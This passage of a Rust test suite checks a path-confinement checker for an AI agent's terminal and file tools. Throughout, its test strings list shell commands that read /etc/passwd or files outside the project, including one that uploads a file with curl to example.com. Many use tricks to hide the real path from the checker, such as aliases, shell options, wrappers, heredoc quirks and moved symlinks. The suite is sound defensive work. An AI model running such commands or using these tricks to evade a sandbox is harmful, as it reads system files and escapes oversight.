        assert_all_escape("terminal", &["for f in ~; do cat \"$f\"; done"]);
        let p = project();
        for call in [
            // Word splitting makes this two arguments, including /etc/passwd.
            "for f in 'a.txt /etc/passwd'; do cat $f; done",
            // Brace expansion is not represented by one Word per result.
            "for f in {a.txt,/etc/passwd}; do cat \"$f\"; done",
            // Another user's home is not known.
            "for f in ~root; do cat \"$f\"; done",
        ] {
            assert!(
                !reach("terminal", call, &p.root).unclear.is_empty(),
                "claims to understand: {call}"
            );
        }
    }

    #[test]
    fn empty_nested_and_controlled_loops_do_not_guess_values() {
        let p = project();
        for call in [
            // No iteration runs, and there is no last value.
            "for f in; do cat \"$f\"; done",
            // An unquoted empty value disappears before cat sees it.
            "for f in \"\"; do cat $f; done",
            // The inner declaration shadows the outer one.
            "for f in a.txt; do for f in src/x.rs; do cat \"$f\"; done; done",
            // The value after done is deliberately not tracked.
            "for f in a.txt; do break; done; cat \"$f\"",
        ] {
            assert!(
                !reach("terminal", call, &p.root).unclear.is_empty(),
                "claims to understand: {call}"
            );
        }
        assert_all_escape(
            "terminal",
            &[
                "for f in /etc/passwd a.txt; do cat \"$f\"; break; done",
                "for f in a.txt /etc/passwd; do cat \"$f\"; continue; done",
            ],
        );
    }

    #[test]
    fn loop_subshells_functions_and_cd_stay_confined() {
        assert_all_inside("terminal", &["for f in a.txt; do (cat \"$f\"); done"]);
        assert_all_escape(
            "terminal",
            &[
                "for f in /etc/passwd; do (cat \"$f\"); done",
                "for f in /etc/passwd; do g() { cat \"$1\"; }; g \"$f\"; done",
                "for d in src; do cd .. && cat \"$d\"; done",
            ],
        );
    }

    #[test]
    fn alias_cannot_hide_a_loop_body_path() {
        assert_all_escape(
            "terminal",
            &[
                // With alias expansion explicitly enabled, the first line is
                // executed before the loop is parsed. readit therefore runs
                // `cat links/passwd`, whose target is outside. Splitting the
                // definition into words misses that relative path.
                "sh -O expand_aliases -c 'alias readit=\"cat links/passwd\"\nfor f in a.txt; do readit; done'",
            ],
        );
    }

    #[test]
    fn nocaseglob_cannot_broaden_a_loop_body_path() {
        // nocaseglob makes L* match links/, unlike the checker's
        // case-sensitive enumeration of the same pattern.
        assert_all_escape(
            "terminal",
            &["shopt -s nocaseglob; for f in a.txt; do cat L*/passwd; done"],
        );
    }

    #[test]
    fn loop_variable_cannot_hide_behind_time_options() {
        assert_all_escape(
            "terminal",
            &[
                // time runs sh with -p as its own option. Treating -p as the
                // program skips shell-code inspection and misses links/passwd.
                "for c in sh; do time -p $c -c 'cat links/passwd'; done",
            ],
        );
    }

    #[test]
    fn time_options_cannot_hide_shell_code() {
        assert_all_escape("terminal", &["time -p sh -c 'cat links/passwd'"]);
    }

    #[test]
    fn coproc_name_cannot_hide_shell_code() {
        assert_all_escape("terminal", &["coproc worker sh -c 'cat links/passwd'"]);
    }

    #[test]
    fn shell_settings_have_no_second_way_in() {
        let calls = [
            // Bash keeps aliases, hashed commands and options in variables.
            "BASH_ALIASES[r]=\"cat links/passwd\"\nr",
            "declare \"BASH_AL\"\"IASES[r]=cat links/passwd\"\nr",
            "BASH_CMDS[ls]=links/passwd; ls",
            "env BASHOPTS=nocaseglob bash -c 'cat L*/passwd'",
            // The same settings as an option of the shell.
            "bash -O nocaseglob -c 'cat L*/passwd'",
            "zsh -o nocaseglob -c 'cat L*/passwd'",
        ];
        assert_all_escape("terminal", &calls);
    }

    #[test]
    fn the_text_a_shell_runs_is_found_behind_any_option() {
        assert_all_escape(
            "terminal",
            &[
                "bash -Oc extglob 'cat links/passwd'",
                "bash -oc pipefail 'cat links/passwd'",
                "rbash -c 'cat links/passwd'",
                "env -u git sh -c 'cat links/passwd'",
            ],
        );
        assert_all_inside(
            "terminal",
            &[
                "bash -o pipefail -c 'cat a.txt'",
                "bash -euo pipefail -c 'cat a.txt'",
                "bash -oc pipefail 'cat a.txt'",
                "env -u git sh -c 'cat a.txt'",
                "nice -n 5 git status",
                "time cat a.txt",
                "for f in a.txt; do time cat $f; done",
            ],
        );
    }

    #[test]
    fn time_options_do_not_hide_which_program_a_loop_runs() {
        let p = project();
        let call = "for c in rm; do time -p $c -r src; done";
        assert!(!reach("terminal", call, &p.root).unclear.is_empty());
    }

    #[test]
    fn a_wrapper_does_not_hide_a_link_that_is_moved_later() {
        for wrapper in ["time", "time -p", "nice", "env", "command"] {
            assert_all_escape(
                "terminal",
                &[&format!(
                    "cd src && {wrapper} ln -s ../secret l && mv l .. && cat ../l"
                )],
            );
        }
    }

    #[test]
    fn loop_variant_limit_refuses_instead_of_guessing() {
        let p = project();
        let at_limit = format!(
            "for f in {}; do cat \"$f\"; done",
            "a.txt ".repeat(MAX_LOOP_VARIANTS)
        );
        assert_eq!(escapes(&p, "terminal", &at_limit), Vec::<String>::new());

        let over_limit = format!(
            "for f in {}; do cat \"$f\"; done",
            "a.txt ".repeat(MAX_LOOP_VARIANTS + 1)
        );
        assert!(
            !reach("terminal", &over_limit, &p.root).unclear.is_empty(),
            "claims to understand: {over_limit}"
        );
        let outside_over_limit = format!(
            "for f in {} /etc/passwd; do cat \"$f\"; done",
            "a.txt ".repeat(MAX_LOOP_VARIANTS)
        );
        assert!(
            !reach("terminal", &outside_over_limit, &p.root)
                .unclear
                .is_empty(),
            "claims to understand: {outside_over_limit}"
        );
    }

    #[test]
    fn safe_loop_cases_remain_conservatively_refused() {
        let p = project();
        for call in [
            // The body never runs.
            "for f in; do cat /etc/passwd; done",
            // Both brace results name files in the project.
            "for f in {a.txt,src/x.rs}; do cat \"$f\"; done",
            // Only the first value is read before break.
            "for f in a.txt /etc/passwd; do cat \"$f\"; break; done",
            // The final value is known in this unconditional, non-empty loop.
            "for f in a.txt; do :; done; cat \"$f\"",
            // The cd has one known destination and the read stays in the project.
            "for d in src; do cd \"$d\"; cat ../a.txt; done",
        ] {
            assert!(
                !escapes(&p, "terminal", call).is_empty(),
                "unexpectedly accepted: {call}"
            );
        }
    }

    #[test]
    fn what_it_cannot_tell_is_reported() {
        let p = project();
        for call in [
            "tar xPf a.tar",
            "tar --absolute-names -xf a.tar",
            "cat $X",
            "cat \"${X}\"",
            "cat $1",
            "cat $(echo L2V0Yw | base64 -d)",
            "for f in *; do cat $f; done",
            "for f in a.txt; do cat \"$g\"; done",
            // Outside the body the variable may never have been set.
            "cat \"$f\"; for f in a.txt; do :; done",
            "for f in a.txt; do :; done; cat \"$f\"",
            "if false; then for f in a.txt; do echo do; done; fi\ncat \"$f/..\"",
            // Something else may give it another value.
            "for f in a.txt; do f=/etc/passwd; cat \"$f\"; done",
            "for f in a.txt; do read f; cat \"$f\"; done",
            "for f in a.txt; do read ? < a.txt; cat \"$f\"; done",
            "x=foo; for f in a.txt; do printf -v ${x:0:1} /etc/passwd; cat \"$f\"; done",
            "x=foo; for f in a.txt; do printf -v \"$y\" /etc/passwd; cat \"$f\"; done",
            "for f in a.txt; do : ${f:=/etc/passwd}; cat \"$f\"; done",
            "for f in a.txt; do : $((f=1)); cat \"$f\"; done",
            "for f in a.txt; do [[ x -eq 0 ]]; cat \"$f\"; done",
            "for f in a.txt; do export $x=/etc/passwd; cat \"$f\"; done",
            "for f in a.txt; do eval \"$x\"; cat \"$f\"; done",
            "for f in a.txt; do trap 'read f' EXIT; cat \"$f\"; done",
            "g() { for f in a.txt; do :; done; }; cat \"$f\"",
            "alias E=done\nfor f in a.txt; do :; E\ncat \"$f/..\"",
            "for f in a.txt; do case x in do) :;; esac; done; cat \"$f\"",
            "for f in a.txt; do for f in /etc/passwd; do :; done; cat \"$f\"; done",
            "IFS=x; for f in ..x; do ls $f; done",
            "for RANDOM in a.txt; do cat \"$RANDOM\"; done",
            // A matched name can hold spaces, or anything else.
            "for f in src/*; do cat $f; done",
            "for f in 'a b'; do cat $f; done",
            "for f in src/*; do cat \"$f\"/[x]; done",
            "for d in src; do cd \"$d\"; done",
            "for f in a.txt; do cat \"${f%.txt}\"; done",
            "for f in $(ls); do cat \"$f\"; done",
            // Which program runs is not left to a variable.
            "for c in ls; do $c; done",
            "for c in ls; do env $c; done",
            "for c in ls; do X=1 \"$c\" src; done",
            "for c in ls; do sh -c \"$c\"; done",
            "$CMD x",
            "cat $'\\x2fetc/passwd'",
            "cat {a,b}",
            "cat ~root/x",
            "cat a$?",
            "cat a$((1))",
            "HOME=/etc; cat ~/passwd",
            "HOME=/etc; cat $HOME/passwd",
            "export HO''ME=/etc; cd",
            "ls | xargs cat",
            "echo 'cat x' | sh",
            "bash -s < a.txt",
            "sh /dev/stdin",
            "source a.txt",
            ". ./a.txt",
            "python3 -c 'print(1)'",
            "python3 -v -c 'print(1)'",
            "python3 -W error.x -c 'print(1)'",
            "python3 <<E\nprint(1)\nE",
            "python3 - < a.txt",
            "perl -ne 'print' a.txt",
            "node --eval 1",
            "sed -n 'w out' a.txt",
            "sed 's/a/b/w out' a.txt",
            "sed 's/a/b/e' a.txt",
            "sed -ne p -e 'r x' a.txt",
            "sed '1e id' a.txt",
            "sed 's/[/]/b/w x' a.txt",
            "sed --exp='w x' a.txt",
            "awk '{ print > \"x\" }' a.txt",
            "awk 'BEGIN { while ((getline l < f) > 0) print l }'",
            "tar cf x -T a.txt",
            "tar --files-fr=a.txt -cf x",
            "rg --pre=./x y",
            "find . -execdir cat x \\;",
            "cat 'unclosed",
            "cd src && ln -s .. l && mv l .. && cat ../l/x",
            "echo $((cat links/passwd))",
        ] {
            assert!(
                !reach("terminal", call, &p.root).unclear.is_empty(),
                "claims to understand: {call}"
            );
        }
        assert!(
            !reach("code_execution", "print(1)", &p.root)
                .unclear
                .is_empty()
        );
    }

    #[test]
    fn a_path_cannot_hide_where_shells_and_this_reader_differ() {
        let p = project();
        let root = p.root.display();
        for call in [
            // The command of `trap` and `for` stands one word further on.
            "trap -- 'cat ../x' EXIT".to_string(),
            "set -- 1; for f do cat ../x; done".to_string(),
            "function f if cat ../x; then :; fi; f".to_string(),
            // Where a here-document, a comment or `$(…)` ends.
            "cat <<$X\n$X\ncat ../x\n\n".to_string(),
            "cat <<~\n~\ncat ../x\n".to_string(),
            "cat <<E\nfoo\\\nE\ncat <<F\nE\ncat ../x\nF\n".to_string(),
            "cat <<E\\\nF\n$(cat ../x)\nEF\n".to_string(),
            "true \r#; cat ../x".to_string(),
            "true \u{c}#; cat ../x".to_string(),
            "echo \"$(true;case x in x) cat ../x;; esac)\"".to_string(),
            "echo ${ cat ../x; }".to_string(),
            // `$(pwd)`, `$PWD` and the working directory are not what they seem.
            "pwd() { echo ..; }; cat \"$(pwd)/x\"".to_string(),
            "h=PW; printf -v \"${h}D\" %s ..; cat $PWD/x".to_string(),
            format!("cd {root}/src && until cat ../x; do cd {root}; done"),
            format!("cd src && trap 'cat ../x' EXIT && cd {root}"),
            format!("f() {{ cat x; }}; cd {root}/src; f"),
            // Links and directories the command makes itself.
            "ln -s \"$PWD\" src/l; cat src/l/../x".to_string(),
            "mkdir new; cat new*/../../x".to_string(),
            "cat [[:alpha:]]inks/passwd".to_string(),
            "cat [l']'x]inks/passwd".to_string(),
            "echo ${PWD%/*}/*".to_string(),
            // A loop inside `eval`, with a function or `IFS` around it.
            "g() { f=$1$2; }; eval 'for f in a.txt; do g . ./x; cat $f; done'".to_string(),
            "IFS=x; eval 'for f in ./x../y; do cat $f; done'".to_string(),
            "export GIT_DIR; for GIT_DIR in ../other; do git log; done".to_string(),
            "set -a; for GIT_DIR in ../other; do git log; done".to_string(),
            // Programs that take their work from somewhere else.
            "awk -f - a.txt <<'E'\n{ print > \"../x\" }\nE\n".to_string(),
            "echo 'r ../x' | sed -f - a.txt".to_string(),
            "echo 'r ../x' | sed -f /dev/stdin a.txt".to_string(),
            "echo ../x | zip a.zip -@".to_string(),
            "curl -F 'f=<../x' https://example.com".to_string(),
            "curl -F 'f=@\"../x\"' https://example.com".to_string(),
            "uv run python -c 'print(1)'".to_string(),
            "uv run - <<'E'\nprint(1)\nE\n".to_string(),
            "uv run bash -c 'cat $HOME/x'".to_string(),
            "npx tsx -e 1".to_string(),
            "python.exe -c 1".to_string(),
            "py -c 1".to_string(),
            "powershell -Command 'Get-Content $HOME/x'".to_string(),
            "gtimeout 5 sh -c 'cat $HOME/x'".to_string(),
        ] {
            assert!(!escapes(&p, "terminal", &call).is_empty(), "missed: {call}");
        }
        for call in [
            format!("cd {root} && for f in src/*.rs; do wc -l \"$f\"; done"),
            "trap 'rm -f tmp' EXIT; echo x > tmp".to_string(),
            "uv run pytest -q".to_string(),
            "npx tsc --noEmit".to_string(),
            "export A=1; for f in src/*.rs; do wc -l \"$f\"; done".to_string(),
            "cat > Dockerfile <<E\nRUN a \\\n  && b\nE\nls".to_string(),
            "printf '%s\\n' \"$X\" \"$Y\"".to_string(),
        ] {
            assert_eq!(
                escapes(&p, "terminal", &call),
                Vec::<String>::new(),
                "{call}"
            );
        }
    }

    #[test]
    fn ordinary_work_inside_stays_inside() {
        assert_all_inside(
            "terminal",
            &[
                "ls -la",
                "echo hello > out.txt 2>&1",
                "echo 'see /usr/share/doc' >> notes.md",
                "cargo test --workspace -- foo::bar 2>/dev/null",
                "RUST_LOG=debug cargo run -- --port 8080 | tee log.txt",
                "git log --oneline -n 5 origin/main..HEAD",
                "git commit -m 'Fix a and/or b'",
                "git push origin main",
                "git diff HEAD~3 -- src",
                "grep -rn 'fn main' src | head -5",
                "find . -name '*.rs' -not -path './target/*'",
                "sed -n '1,20p' a.txt",
                "sed -i 's/a/b/g; s|x|y|' a.txt",
                "sed '/x/d;$a the end' a.txt",
                "awk -F: '{ print $1 }' a.txt",
                "cut -d/ -f1 a.txt",
                "cat a.txt | tr '/' '_' | sort | uniq -c",
                "cat *.txt src/*",
                "test -f a.txt && echo yes || echo no",
                "for i in 1 2 3; do echo $i; done",
                "for f in src/*.rs; do wc -l \"$f\"; done",
                "for f in a.txt src/x.rs; do grep -c fn $f; done",
                "for f in *.txt; do\n  cp \"$f\" \"src/$f.bak\"\ndone",
                "for d in src src/deep; do ls -la $d; done | head",
                "for d in src; do for f in a.txt; do echo \"$d/$f\" >> \"$d/list\"; done; done",
                "for f in a.txt; do if [ -f \"$f\" ]; then rm -f \"${f}\"; fi; done",
                "for t in build test; do cargo $t --quiet; done",
                "while true; do for f in a.txt; do cat \"$f\"; done; break; done",
                "if [ $? -eq 0 ]; then echo ok; fi",
                "echo \"$(date)\" $USER",
                "cat > src/x.rs <<'EOF'\nuse /etc/x; don't $(care)\nEOF\ncargo build",
                "python3 -m pytest -q",
                "python3 -u script.py --verbose",
                "node server.js -p 3000",
                "sh ./build.sh fast",
                "sh -c 'ls src && wc -l a.txt'",
                "curl -fsSL https://example.com/a/b -o x.html",
                "git clone https://github.com/a/b.git",
                "mkdir -p src/new && cp a.txt src/new/",
                "ls $PWD ${PWD}/src",
                "make -j4 && ./run.sh",
                "X=$(date); echo $X",
                "git -C src status",
                "grep -R foo src",
            ],
        );
    }

    #[test]
    fn file_tools_are_read_as_the_tool_reads_them() {
        for (tool, calls) in [
            (
                "fs",
                &[
                    "read /etc/passwd",
                    "read links/passwd",
                    "cat links/etc/passwd 0 5",
                    "tree ..",
                    "glob links/etc/*.conf",
                    "find .. x",
                    "write links/new text",
                    r#"{"operation":"read","path":"links/passwd"}"#,
                    r#"{"operation":"read","path":"links/etc/a b"}"#,
                    r#"{"operation":"read","file":"a.txt","path":"/etc/a b"}"#,
                    r#"{"op":"read","where":"/etc/passwd"}"#,
                ][..],
            ),
            (
                "edit",
                &[
                    "write links/passwd x",
                    "replace links/passwd a ||| b",
                    "lines links/passwd 1-2 ||| x",
                    "rewrite links/passwd\nx",
                    "diff ../x\n@@ -1 +1 @@",
                    r#"{"file":"links/passwd","old_string":"a","new_string":"b"}"#,
                    r#"{"file":"~/x","new_string":"b"}"#,
                ],
            ),
            (
                "search",
                &[
                    "root links/etc",
                    "--path .. -- x",
                    r#"{"query":"x","path":"links/etc"}"#,
                ],
            ),
            (
                "grep",
                &["root links/passwd", r#"{"pattern":"x","path":"/etc"}"#],
            ),
            (
                "git",
                &[
                    "--repo .. status",
                    "diff ../x",
                    "add '../x'",
                    "push /srv/repo main",
                    r#"{"command":"status","repo":"links/etc"}"#,
                ],
            ),
            ("test", &["run ..", r#"{"path":"/srv"}"#]),
            ("lsp", &["symbols links/passwd"]),
            ("refactor", &["rename_symbol links/passwd 1 1 x"]),
            ("vision", &["links/passwd --question what"]),
            ("repo_map", &[".."]),
            ("android", &["files read links/passwd", "files list"]),
            // A command wrapped twice is unwrapped twice before it runs.
            (
                "terminal",
                &[r#"{"command":"{\"command\":\"cat links/passwd\"}"}"#],
            ),
        ] {
            assert_all_escape(tool, calls);
        }
        assert_all_inside(
            "fs",
            &[
                "read a.txt",
                "write src/b.txt see ../../../x /etc",
                "list .",
            ],
        );
        assert_all_inside(
            "edit",
            &["replace a.txt /etc/x ||| ../../y", "read inner/x"],
        );
        assert_all_inside("search", &["-- /etc/passwd ../..", "--path src -- /etc"]);
        assert_all_inside("git", &["commit see /etc/x", "status", "log --format=%H 3"]);
        assert_all_inside("lsp", &["diagnostics /all"]);
        assert_all_inside("web_search", &["/etc/passwd"]);
    }

    #[test]
    fn a_repository_that_starts_above_counts_as_outside() {
        let p = project();
        let sub = p.root.join("src");
        for (tool, call) in [("git", "stage-all"), ("terminal", "git add -A")] {
            let found = reach(tool, call, &sub);
            assert!(
                found.paths.iter().any(|(_, real)| *real == p.root),
                "{tool} {call}: {:?}",
                found.paths
            );
        }
    }

    #[test]
    fn wildcards_match_like_the_shell_or_wider() {
        for (pattern, name, want) in [
            ("*", "x", true),
            ("a*c", "abbc", true),
            ("a*c", "abb", false),
            ("?b", "ab", true),
            ("[ab]c", "bc", true),
            ("[]x]c", "xc", true),
            ("x[", "x[", true),
            ("a", "b", false),
            (
                "a*a*a*a*a*a*a*a*b",
                "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
                false,
            ),
        ] {
            assert_eq!(matches_pattern(pattern, name), want, "{pattern} {name}");
        }
    }
}
